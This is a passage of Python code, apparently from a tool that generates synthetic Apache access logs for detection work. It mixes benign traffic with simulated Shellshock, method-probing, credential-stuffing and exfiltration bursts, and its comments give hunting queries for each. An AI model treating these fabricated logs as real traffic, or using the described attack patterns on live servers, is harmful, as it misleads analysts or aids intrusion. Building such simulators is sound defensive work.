            status_code = random.choices(["500", "200", "404"], weights=[0.5, 0.3, 0.2])[0]
            logs.append(_build_access_log_line(
                config, attacker_ip, "GET", url, status_code, shellshock_agent, "-",
                random.randint(0, 500)))

        elif attack_type == "method_probing":
            # Enumerate allowed HTTP methods as a reconnaissance step.
            # TRACE (XST attack), CONNECT (SSRF setup), PROPFIND (WebDAV enumeration).
            # A hardened server returns 405 Method Not Allowed; a misconfigured one may 200.
            # Hunt: method in (TRACE, CONNECT, PROPFIND, TRACK, DEBUG) — almost never legitimate
            method, url, status_code = random.choice(_PROBE_METHODS)
            logs.append(_build_access_log_line(
                config, attacker_ip, method, url, status_code, user_agent, "-",
                random.randint(0, 300)))

        elif attack_type == "credential_stuffing":
            # DISTRIBUTED: each attempt originates from a DIFFERENT external IP (botnet).
            # This is the key distinction from auth_bruteforce (single IP, high volume).
            # Typically one attempt per IP to stay under per-IP rate limiting.
            # Hunt: count_distinct(source_ip) on status=401 to same URL over time window
            stuffing_ip = _random_external_ip()
            logs.append(_build_access_log_line(
                config, stuffing_ip, "POST", "/api/auth", "401",
                user_agent, "-", 280, username=_session_username))

        elif attack_type == "data_exfiltration":
            # Authenticated session (stolen credentials) downloading large amounts of data.
            # Same source IP, same username, repeated requests to bulk-export endpoints.
            # Each individual request may look plausible; the anomaly is total volume.
            # Hunt: sum(bytes_sent) by source_ip, username over 1h | filter sum > 50MB
            bytes_sent = random.randint(500000, 5000000)  # 500KB–5MB per request
            logs.append(_build_access_log_line(
                config, attacker_ip, "GET", exfil_url, "200",
                user_agent, "-", bytes_sent, username=exfil_username))

        time.sleep(random.uniform(0.1, 0.3))

    return (logs, attack_type)


# SCENARIO LOG (coordinated simulator)

def _generate_scenario_log(config, scenario):
    """Generates a log for a correlated attack scenario from the orchestrator."""
    print(f"    - Apache Module creating scenario log for user {scenario.get('source_user')}")
    source_ip  = scenario.get('source_ip')
    user_agent = scenario.get('user_agent', _get_user_agent(config, "benign"))
    url        = scenario.get('url', '/download.php?file=update.exe')
    status_code = scenario.get('status_code', '200')
    bytes_sent  = random.randint(100000, 500000)
    return _build_access_log_line(
        config, source_ip, "GET", url, status_code, user_agent, "-", bytes_sent)


# MAIN ENTRY POINT

def generate_log(config, scenario=None, threat_level="Realistic",
                 benign_only=False, context=None, scenario_event=None):
    """Main function to generate either a standalone or scenario-based log.

    Each call runs on one web server: the scenario's context["server_ip"], else a random one
    of apache_config.server_ips."""
    _SERVER.ip = (context or {}).get("server_ip") or random.choice(_server_ips(config))
    try:
        return _generate_log(config, scenario, threat_level, benign_only, context, scenario_event)
    finally:
        _SERVER.ip = None


def _generate_log(config, scenario, threat_level, benign_only, context, scenario_event):
    global last_threat_event_time
    session_context = (context or {}).get('session_context')

    if scenario:
        return _generate_scenario_log(config, scenario)

    # --- Specific threat forced dispatch ---
    if scenario_event and scenario_event in _ATTACK_TYPES:
        last_threat_event_time = time.time()
        return _generate_attack_burst(config, session_context, forced_type=scenario_event,
                                      src_ip=(context or {}).get('src_ip'))

    # --- Threat generation (skipped entirely when benign_only=True) ---
    if not benign_only:
        if threat_level == "Insane":
            if random.random() < 0.9:
                last_threat_event_time = time.time()
                return _generate_attack_burst(config, session_context)
        else:
            interval = config.get('threat_generation_levels', {}).get(threat_level, 7200)
            if (time.time() - last_threat_event_time) > interval:
                last_threat_event_time = time.time()
                return _generate_attack_burst(config, session_context)

    # --- Benign traffic type selection ---
    # A single weighted draw selects the benign log category for this call.
    # Weights approximate real Apache log distributions:
    #   access      ~76%  — standard page/API requests (GET, POST)
    #   error        10%  — routine notice/warn/error server-side events
    #   health_check  6%  — load balancer / k8s liveness probes (GET /health)
    #   options       4%  — CORS preflight from browser SPA (OPTIONS /api/*)
    #   head          2%  — CDN / link-checker / monitoring (HEAD)
    #   crawler       2%  — Googlebot, bingbot, Twitterbot (GET /robots.txt)
    benign_type = random.choices(
        ["access", "error", "health_check", "options", "head", "crawler"],
        weights=[76, 10, 6, 4, 2, 2],
        k=1,
    )[0]

    if benign_type == "error":
        return _generate_routine_error_log(config)
    elif benign_type == "health_check":
        return _generate_health_check(config)
    elif benign_type == "options":
        return _generate_options_preflight(config)
    elif benign_type == "head":
        return _generate_head_request(config)
    elif benign_type == "crawler":
        return _generate_crawler_request(config)

    # --- Benign access log (76% of calls) ---
    source_info = random.choice(config.get('benign_ingress_sources', [{}]))
    source_ip   = rand_ip_from_network(ip_network(source_info.get("ip_range", "68.0.0.0/11"), strict=False))
    referer    = random.choice(config.get(CONFIG_KEY, {}).get("referers", ["-"]))
    user_agent = _get_user_agent(config, event_type="benign")
    username   = "-"

    if random.random() < 0.1:
        if session_context:
            username = random.choice(list(session_context.keys()))
        else:
            username = random.choice(
                list(config.get('zscaler_config', {}).get('users', {}).keys()) or ['unknown_user'])

    # Status code distribution: 90% success, realistic error tail.
    # 302 Temporary Redirect included — more common than 301 in live logs.
    benign_status_codes = ["200", "304", "301", "302", "404", "500"]
    weights             = [0.90,  0.04,  0.01,  0.01,  0.02,  0.01]
    status_code = random.choices(benign_status_codes, weights=weights, k=1)[0]

    bytes_sent = 0
    url    = ""
    method = "GET"

    if status_code == "200":
        r = random.random()
        if r < 0.02:
            bytes_sent = random.randint(1000000, 5000000)
            url = "/assets/large-download.zip"
        elif r < 0.10:
            bytes_sent = random.randint(100000, 500000)
            url = "/images/high-res-promo.jpg"
        else:
            bytes_sent = random.randint(2000, 15000)
            url = random.choice(config.get(CONFIG_KEY, {}).get("benign_urls", ["/index.html"]))
            # API and form endpoints receive POST in real web traffic
            if url in ("/api/v1/userinfo", "/contact.php"):
                method = random.choices(["GET", "POST"], weights=[0.3, 0.7])[0]

    elif status_code == "304":
        bytes_sent = 0
        url = random.choice(config.get(CONFIG_KEY, {}).get("benign_urls", ["/index.html"]))

    elif status_code == "301":
        url, bytes_sent = "/old-page.html", 178

    elif status_code == "302":
        url = random.choice(["/login", "/auth/sso", "/index.html"])
        bytes_sent = 0

    elif status_code == "404":
        url       = random.choice(["/missing.css", "/images/old_logo.png", "/favicon.ico"])
        bytes_sent = 302

    elif status_code == "500":
        url, bytes_sent = "/api/v1/user/search", 521

    return _build_access_log_line(
        config, source_ip, method, url, status_code,
        user_agent, referer, bytes_sent, username=username)
